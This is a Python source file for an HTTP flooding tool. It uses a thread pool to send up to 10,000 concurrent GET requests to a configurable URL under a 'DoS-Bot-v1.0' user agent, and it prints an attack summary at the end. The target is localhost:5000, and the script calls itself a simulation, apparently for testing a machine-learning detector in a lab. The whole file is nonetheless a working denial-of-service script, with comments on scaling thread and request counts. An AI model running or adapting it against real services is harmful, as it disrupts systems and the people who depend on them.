import requests
import concurrent.futures 
import time
import os

# --- CONFIGURATION ---
# CRITICAL: Target the Node.js Proxy (Port 5000)
URL = "http://localhost:5000/"  
ATTACK_HEADERS = {
    'User-Agent': 'DoS-Bot-v1.0'  # ML Signature
}
# Threads: 20 → 50 → 100 → 150 → 200+
# Requests: 200 → 1000 → 5000 → 10000+
NUM_WORKERS = 100  # Number of concurrent threads 
TOTAL_REQUESTS = 10000 # Total number of requests to attempt (High volume for a quick demonstration)

def send_request(url):
    """Worker function to send a single attack request and log the result."""
    
    try:
        # Use a timeout (critical to prevent hanging on a crashing server)
        response = requests.get(url, headers=ATTACK_HEADERS, timeout=5) 
        
        # Log successful connection attempts (Status 200, 403, or 503)
        # We print here to confirm the script is active
        print(f"[{os.getpid()}] SENT: {response.status_code}") 
        return True
        
    except requests.exceptions.RequestException as e:
        # Log all failures (timeouts or connection resets)
        print(f"[FAIL] ABORTED: {e.__class__.__name__}")
        return False

if __name__ == '__main__':
    # Prepare the list of URLs for the thread pool
    urls_to_attack = [URL] * TOTAL_REQUESTS
    
    start_time = time.time()
    successful_count = 0
    failed_count = 0

    print("="*40)
    print(f"🚀 LAUNCHING ROBUST DoS SIMULATION ({NUM_WORKERS} threads)")
    print(f"Target: {URL}")
    print("Use CTRL+C to abort cleanly.")
    print("="*40)

    try:
        # ThreadPoolExecutor is managed within a context manager for safe cleanup
        with concurrent.futures.ThreadPoolExecutor(max_workers=NUM_WORKERS) as executor:
            # Map the send_request function to all URLs
            results = executor.map(send_request, urls_to_attack)

            # Aggregate results while running
            for success in results:
                if success:
                    successful_count += 1
                else:
                    failed_count += 1
            
    except KeyboardInterrupt:
        print("\n\n🛑 Attack Interrupted by User (CTRL+C). Cleaning up threads...")
        # The executor handles cleanup gracefully due to the 'with' block.
        
    except Exception as e:
        print(f"\nCRITICAL ERROR during execution: {e}")

    end_time = time.time()

    print("\n" + "="*40)
    print("📊 ATTACK SUMMARY")
    print(f"Time Elapsed: {end_time - start_time:.2f} seconds")
    print(f"Total Attempts: {TOTAL_REQUESTS}")
    print(f"Requests Sent/Successful Status: {successful_count}")
    print(f"Requests Failed/Blocked: {failed_count}")
    print("="*40)